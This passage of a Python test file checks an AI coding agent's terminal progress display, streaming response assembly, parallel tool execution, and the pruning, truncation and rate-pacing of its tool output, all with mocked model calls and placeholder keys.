    monkeypatch.setattr("forge.tools.web_and_todo_tools.TODO_FILE", tmp_path / "missing_todos.json")

    # 1. Descriptive tool label formatting
    assert format_tool_label("Write", '{"path": "app/main.py"}') == "Write(app/main.py)"
    assert format_tool_label("Edit", '{"path": "tests/test_pos.py"}') == "Edit(tests/test_pos.py)"
    assert format_tool_label("Bash", '{"command": "uv run pytest -q"}') == "Bash(uv run pytest -q)"
    long_bash = format_tool_label("Bash", {"command": "echo " + ("a" * 80)})
    assert long_bash.startswith("Bash(") and len(long_bash) <= 61 and "..." in long_bash
    assert format_tool_label("VerifyProject", "{}") == "VerifyProject"
    assert format_tool_label("PreviewWebApp", '{"url": "http://127.0.0.1:8000"}') == "PreviewWebApp(http://127.0.0.1:8000)"

    # 2. Live progress header, real-time tokens/cost, tool output preview, dynamic todos, and completion panel
    buf = StringIO()
    bell_calls = {"n": 0}
    console = Console(file=buf, width=120, height=30, force_terminal=False)
    monkeypatch.setattr(console, "bell", lambda: bell_calls.__setitem__("n", bell_calls["n"] + 1))

    tui = StreamingTUI(console=console)
    rendered_panels = []

    class FakeLive:
        def __init__(self, renderable, *args, **kwargs):
            rendered_panels.append(renderable)

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

        def update(self, renderable):
            rendered_panels.append(renderable)

    monkeypatch.setattr("forge.interface.tui.Live", FakeLive)

    def simulated_turn():
        tui.on_event("step_start", {"step": 1, "max_steps": 40, "tokens": 0, "cost_usd": 0.0})
        tui.on_event("llm_usage", {"step": 1, "max_steps": 40, "tokens": 320, "cost_usd": 0.00125})
        tui.on_event("tool_call", {"tool": "Write", "arguments": '{"path": "app/main.py"}'})
        tui.on_event(
            "tool_result",
            {
                "tool": "Write",
                "arguments": '{"path": "app/main.py"}',
                "result_preview": '{"status": "ok", "path": "app/main.py"}',
                "tokens": 320,
                "cost_usd": 0.00125,
            },
        )
        tui.on_event("step_start", {"step": 2, "max_steps": 40, "tokens": 320, "cost_usd": 0.00125})
        tui.on_event("tool_call", {"tool": "VerifyProject", "arguments": "{}"})
        tui.on_event(
            "tool_result",
            {
                "tool": "VerifyProject",
                "arguments": "{}",
                "result_preview": '{"status": "green", "all_passed": true, "results": [{"output": "2 passed in 1.10s"}]}',
                "tokens": 640,
                "cost_usd": 0.0025,
            },
        )
        tui.on_event("tool_call", {"tool": "PreviewWebApp", "arguments": '{"url": "http://127.0.0.1:8000"}'})
        tui.on_event(
            "tool_result",
            {
                "tool": "PreviewWebApp",
                "arguments": '{"url": "http://127.0.0.1:8000"}',
                "result_preview": '{"status": "running", "url": "http://127.0.0.1:8000", "pid": 99}',
            },
        )
        tui.on_event(
            "turn_complete",
            {
                "steps": 2,
                "max_steps": 40,
                "tokens": 640,
                "cost_usd": 0.0025,
                "files": ["app/main.py"],
                "preview_url": "http://127.0.0.1:8000",
            },
        )
        return "All done"

    assert tui.run_with_live(simulated_turn) == "All done"

    # Verify live panels had step header, descriptive labels, live preview, and real-time tokens
    panel_texts = ["\n".join(str(r) for r in p.renderable.renderables) for p in rendered_panels]
    assert any("Step 2/40" in txt and "Phase: Verifying" in txt for txt in panel_texts)
    assert any("✔ Write(app/main.py)" in txt for txt in panel_texts)
    assert any("2 passed in 1.10s" in txt for txt in panel_texts)
    assert any("Server running at http://127.0.0.1:8000" in txt for txt in panel_texts)
    assert any("Tokens: 640 | Cost: $0.00250" in str(p.subtitle) for p in rendered_panels)

    # Verify bell + completion summary panel printed after Live exited
    assert bell_calls["n"] == 1
    out_text = buf.getvalue()
    assert "FORGE Task Completed" in out_text
    assert "Steps: 2/40" in out_text
    assert "app/main.py" in out_text
    assert "http://127.0.0.1:8000" in out_text

    # 3. Verify AgentTurnFlow sets suppress_flow_events=True and emits turn_complete without CrewAI banners
    router = ModelRouter(models=["mock/model"])
    monkeypatch.setattr(router, "chat", lambda msgs, tools=None, **kw: _mock_text_response("Clean finish"))
    seen_events = []
    loop = AgentLoop(router=router, auto_verify=False, on_event=lambda et, pl: seen_events.append((et, pl)))
    assert loop.run_turn("Ping") == "Clean finish"
    event_types = [et for et, _ in seen_events]
    assert "step_start" in event_types
    assert "llm_usage" in event_types
    assert "turn_complete" in event_types


def test_router_streaming_chunk_assembly_and_low_reasoning_params(monkeypatch):
    from types import SimpleNamespace
    from forge.orchestrator.router import ModelRouter

    monkeypatch.setenv("GEMINI_API_KEY", "AIzaDummyGeminiKey12345")
    captured_kwargs = {}
    streamed_tokens: list[str] = []

    def fake_completion(**kwargs):
        captured_kwargs.update(kwargs)
        chunks = [
            SimpleNamespace(
                choices=[SimpleNamespace(delta=SimpleNamespace(content="Hello ", tool_calls=None))],
                usage=None,
            ),
            SimpleNamespace(
                choices=[
                    SimpleNamespace(
                        delta=SimpleNamespace(
                            content="world!",
                            tool_calls=[
                                SimpleNamespace(
                                    index=0,
                                    id="call_stream_1",
                                    type="function",
                                    function=SimpleNamespace(name="Read", arguments='{"path": '),
                                )
                            ],
                        )
                    )
                ],
                usage=None,
            ),
            SimpleNamespace(
                choices=[
                    SimpleNamespace(
                        delta=SimpleNamespace(
                            content=None,
                            tool_calls=[
                                SimpleNamespace(
                                    index=0,
                                    id=None,
                                    type=None,
                                    function=SimpleNamespace(name=None, arguments='"main.py"}'),
                                )
                            ],
                        )
                    )
                ],
                usage=SimpleNamespace(prompt_tokens=15, completion_tokens=7, total_tokens=22),
            ),
        ]
        return iter(chunks)

    monkeypatch.setattr("litellm.completion", fake_completion)

    router = ModelRouter(models=["gemini/gemini-2.5-flash"])
    resp = router.chat(
        [{"role": "user", "content": "Read main.py"}],
        on_token=lambda tok: streamed_tokens.append(tok),
    )

    assert captured_kwargs["stream"] is True
    assert captured_kwargs["reasoning_effort"] == "low"
    assert captured_kwargs["thinking"] == {"type": "enabled", "budget_tokens": 512}
    assert streamed_tokens == ["Hello ", "world!"]
    msg = resp.choices[0].message
    assert msg.content == "Hello world!"
    assert len(msg.tool_calls) == 1
    assert msg.tool_calls[0].id == "call_stream_1"
    assert msg.tool_calls[0].function.name == "Read"
    assert msg.tool_calls[0].function.arguments == '{"path": "main.py"}'
    assert resp.usage.total_tokens == 22


def test_parallel_multi_tool_execution_and_aggressive_pruning(tmp_path, monkeypatch):
    import threading
    import time as real_time
    from types import SimpleNamespace
    from forge.orchestrator.loop import AgentLoop, prune_old_tool_outputs
    from forge.orchestrator.router import ModelRouter

    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("forge.sandbox.guard.WORKSPACE_ROOT", tmp_path)
    monkeypatch.setattr("forge.state.session.SESSION_FILE", tmp_path / ".forge" / "last_session.json")
    monkeypatch.setattr("forge.state.checkpoints.TURN_ARCHIVE_FILE", tmp_path / ".forge" / "turns.json")
    monkeypatch.setattr("forge.orchestrator.loop.TELEMETRY_FILE", tmp_path / ".forge" / "telemetry.jsonl")
    monkeypatch.setattr("forge.state.telemetry.TRANSCRIPT_FILE", tmp_path / ".forge" / "transcript.jsonl")

    # 1. Aggressive pruning defaults: keep_recent=2, single-line <=100 chars for older, 1800-char cap for recent
    msgs = [{"role": "system", "content": "sys"}]
    for i in range(4):
        msgs.append({"role": "tool", "tool_call_id": f"tc_{i}", "content": f"line1_{i}\nline2_{i}_" + ("z" * 2500)})

    pruned = prune_old_tool_outputs(msgs)
    assert pruned == 4
    assert len(msgs[1]["content"]) <= 100
    assert "\n" not in msgs[1]["content"]
    assert "[pruned earlier tool output]" in msgs[1]["content"]
    assert len(msgs[2]["content"]) <= 100
    assert len(msgs[3]["content"]) <= 1800
    assert msgs[3]["content"].endswith("[capped]")
    assert len(msgs[4]["content"]) <= 1800
    assert msgs[4]["content"].endswith("[capped]")

    # 2. Parallel non-conflicting tools vs serialized conflicting writes
    router = ModelRouter(models=["mock/model"])
    step = {"n": 0}

    def fake_chat(call_msgs, tools=None, **kwargs):
        step["n"] += 1
        if step["n"] == 1:
            tcs = [
                SimpleNamespace(id="tc_a", function=SimpleNamespace(name="Read", arguments='{"path": "a.py"}')),
                SimpleNamespace(id="tc_b", function=SimpleNamespace(name="Read", arguments='{"path": "b.py"}')),
                SimpleNamespace(id="tc_w1", function=SimpleNamespace(name="Write", arguments='{"path": "same.py", "content": "1"}')),
                SimpleNamespace(id="tc_w2", function=SimpleNamespace(name="Write", arguments='{"path": "same.py", "content": "2"}')),
            ]
            return SimpleNamespace(
                choices=[
                    SimpleNamespace(
                        message=SimpleNamespace(
                            content="",
                            tool_calls=tcs,
                            model_dump=lambda: {
                                "role": "assistant",
                                "content": "",
                                "tool_calls": [
                                    {
                                        "id": tc.id,
                                        "type": "function",
                                        "function": {"name": tc.function.name, "arguments": tc.function.arguments},
                                    }
                                    for tc in tcs
                                ],
                            },
                        )
                    )
                ],
                usage=SimpleNamespace(total_tokens=15),
            )
        return _mock_text_response("Parallel tools complete")

    monkeypatch.setattr(router, "chat", fake_chat)

    lock = threading.Lock()
    active_reads = {"cur": 0, "max": 0}
    active_same_writes = {"cur": 0, "max": 0}
    write_sequence: list[str] = []

    def fake_execute(name, raw_args, *args, **kw):
        parsed_args = json.loads(raw_args)
        path = parsed_args["path"]
        if name == "Read":
            with lock:
                active_reads["cur"] += 1
                active_reads["max"] = max(active_reads["max"], active_reads["cur"])
            real_time.sleep(0.05)
            with lock:
                active_reads["cur"] -= 1
            return json.dumps({"ok": True, "path": path})
        with lock:
            active_same_writes["cur"] += 1
            active_same_writes["max"] = max(active_same_writes["max"], active_same_writes["cur"])
            write_sequence.append(parsed_args["content"])
        real_time.sleep(0.03)
        with lock:
            active_same_writes["cur"] -= 1
        return json.dumps({"ok": True, "path": path, "content": parsed_args["content"]})

    monkeypatch.setattr("forge.orchestrator.loop.execute_tool", fake_execute)

    loop = AgentLoop(router=router, auto_verify=False)
    assert loop.run_turn("Run tools") == "Parallel tools complete"
    assert active_reads["max"] >= 2
    assert active_same_writes["max"] == 1
    assert write_sequence == ["1", "2"]
    tool_msgs = [m for m in loop.messages if m.get("role") == "tool"]
    assert [m["tool_call_id"] for m in tool_msgs] == ["tc_a", "tc_b", "tc_w1", "tc_w2"]


def test_auto_compact_24k_duplicate_read_guard_6k_truncation_and_free_tier_pacing(tmp_path, monkeypatch):
    from types import SimpleNamespace
    from forge.orchestrator.loop import (
        AgentLoop,
        auto_compact_tool_history,
        truncate_large_tool_result,
    )
    from forge.orchestrator.router import ModelRouter

    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("forge.sandbox.guard.WORKSPACE_ROOT", tmp_path)
    monkeypatch.setattr("forge.state.session.SESSION_FILE", tmp_path / ".forge" / "last_session.json")
    monkeypatch.setattr("forge.state.checkpoints.TURN_ARCHIVE_FILE", tmp_path / ".forge" / "turns.json")
    monkeypatch.setattr("forge.orchestrator.loop.TELEMETRY_FILE", tmp_path / ".forge" / "telemetry.jsonl")
    monkeypatch.setattr("forge.state.telemetry.TRANSCRIPT_FILE", tmp_path / ".forge" / "transcript.jsonl")

    # (a) Auto-compaction triggers above 24,000 tokens and preserves latest 4 messages
    big_chunk = "word " * 26000  # > 24k tokens (~26k words)
    msgs = [
        {"role": "system", "content": "sys"},
        {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                {"id": "t_read", "type": "function", "function": {"name": "Read", "arguments": '{"path": "a.py"}'}},
                {"id": "t_glob", "type": "function", "function": {"name": "Glob", "arguments": '{"pattern": "*"}'}},
                {"id": "t_bash", "type": "function", "function": {"name": "Bash", "arguments": '{"command": "ls"}'}},
            ],
        },
        {"role": "tool", "tool_call_id": "t_read", "content": big_chunk},
        {"role": "tool", "tool_call_id": "t_glob", "content": "file1\nfile2\n" + ("g" * 500)},
        {"role": "tool", "tool_call_id": "t_bash", "content": "stdout\n" + ("b" * 500)},
        {"role": "assistant", "content": "tail_1"},
        {"role": "user", "content": "tail_2"},
        {"role": "assistant", "content": "", "tool_calls": [{"id": "t_recent", "type": "function", "function": {"name": "Read", "arguments": '{"path": "b.py"}'}}]},
        {"role": "tool", "tool_call_id": "t_recent", "content": "recent_full_output_" + ("r" * 400)},
    ]
    compacted_n = auto_compact_tool_history(msgs, token_threshold=24000, max_turns=12, keep_recent_messages=4)
    assert compacted_n == 3
    assert msgs[2]["content"] == "[truncated prior tool output]"
    assert msgs[3]["content"] == "[truncated prior tool output]"
    assert msgs[4]["content"] == "[truncated prior tool output]"
    assert msgs[-1]["content"].startswith("recent_full_output_")

    # (b) Oversized Read & Bash outputs > 6,000 chars are truncated with line-range marker
    huge_read = "line\n" * 2000
    trunc_read = truncate_large_tool_result("Read", huge_read, max_chars=6000)
    assert len(trunc_read) <= 6000
    assert "[output truncated; use line ranges]" in trunc_read
    trunc_bash = truncate_large_tool_result("Bash", "x" * 7500, max_chars=6000)
    assert len(trunc_bash) <= 6000
    assert "[output truncated; use line ranges]" in trunc_bash

    # (c) Duplicate consecutive Read returns short anti-loop hint; Write clears cache for re-read
    router = ModelRouter(models=["mock/model"])
    step = {"n": 0}

    def make_tc(tc_id: str, name: str, args: dict):
        arg_str = json.dumps(args)
        return SimpleNamespace(
            choices=[
                SimpleNamespace(
                    message=SimpleNamespace(
                        content="",
                        tool_calls=[SimpleNamespace(id=tc_id, function=SimpleNamespace(name=name, arguments=arg_str))],
                        model_dump=lambda: {
                            "role": "assistant",
                            "content": "",
                            "tool_calls": [{"id": tc_id, "type": "function", "function": {"name": name, "arguments": arg_str}}],
                        },
                    )
                )
            ],
            usage=SimpleNamespace(total_tokens=10),
        )

    def fake_chat(call_msgs, tools=None, **kw):
        step["n"] += 1
        if step["n"] == 1:
            return make_tc("r1", "Read", {"path": "main.py"})
        if step["n"] == 2:
            # Same file & range without Write/Edit -> blocked with short hint
            return make_tc("r2", "Read", {"path": "main.py", "start_line": 1})
        if step["n"] == 3:
            return make_tc("w1", "Write", {"path": "main.py", "content": "updated = True\n"})
        if step["n"] == 4:
            # After Write, re-reading main.py is allowed again
            return make_tc("r3", "Read", {"path": "main.py"})
        return _mock_text_response("Finished cleanly")

    monkeypatch.setattr(router, "chat", fake_chat)
    exec_log: list[str] = []

    def fake_exec(name, raw_args, cancel_event=None):
        exec_log.append(f"{name}:{json.loads(raw_args)['path']}")
        if name == "Read":
            return json.dumps({"content": "1: " + ("a" * 6500)})
        return json.dumps({"status": "ok"})

    monkeypatch.setattr("forge.orchestrator.loop.execute_tool", fake_exec)
    truncated_seen: list[str] = []
    orig_trunc = truncate_large_tool_result

    def spy_trunc(tname, res, max_chars=6000):
        out = orig_trunc(tname, res, max_chars=max_chars)
        truncated_seen.append(out)
        return out

    monkeypatch.setattr("forge.orchestrator.loop.truncate_large_tool_result", spy_trunc)
    loop = AgentLoop(router=router, auto_verify=False)
    assert loop.run_turn("Edit main.py") == "Finished cleanly"
    assert exec_log == ["Read:main.py", "Write:main.py", "Read:main.py"]
    tool_outputs = [m["content"] for m in loop.messages if m.get("role") == "tool"]
    assert tool_outputs[1] == "File already read above — do not re-read; proceed directly to writing/editing code."
    assert len(truncated_seen[0]) <= 6000
    assert "[output truncated; use line ranges]" in truncated_seen[0]
    assert len(tool_outputs[-1]) <= 6000

    # (d) Free-tier pacing enforces 2.0s spacing between consecutive gemini/* / groq/* calls & honors FORGE_STEP_DELAY
    monkeypatch.delenv("FORGE_STEP_DELAY", raising=False)
    monkeypatch.setenv("GEMINI_API_KEY", "AIzaFakeKey")
    sleeps: list[float] = []
    monkeypatch.setattr("forge.orchestrator.router.time.sleep", lambda s: sleeps.append(s))
    mono_vals = iter([100.0, 100.2, 102.5])
    monkeypatch.setattr("forge.orchestrator.router.time.monotonic", lambda: next(mono_vals))
    monkeypatch.setattr(
        "litellm.completion",
        lambda **kw: SimpleNamespace(
            choices=[SimpleNamespace(message=SimpleNamespace(content="ok", tool_calls=None))],
            usage=SimpleNamespace(total_tokens=5, prompt_tokens=2),
        ),
    )
    monkeypatch.setattr("litellm.completion_cost", lambda completion_response: 0.0)

    paced_router = ModelRouter(models=["gemini/gemini-3.5-flash-lite"])
    paced_router.chat([{"role": "user", "content": "one"}])
    paced_router.chat([{"role": "user", "content": "two"}])
    assert len(sleeps) == 1
    assert abs(sleeps[0] - 1.8) < 0.05

    monkeypatch.setenv("FORGE_STEP_DELAY", "0.5")
    sleeps.clear()
    mono_vals2 = iter([200.0, 200.1, 200.6])
    monkeypatch.setattr("forge.orchestrator.router.time.monotonic", lambda: next(mono_vals2))
    paced_router2 = ModelRouter(models=["groq/llama-3.3-70b-versatile"])
    paced_router2.chat([{"role": "user", "content": "one"}])
    paced_router2.chat([{"role": "user", "content": "two"}])
    assert len(sleeps) == 1
    assert abs(sleeps[0] - 0.4) < 0.05






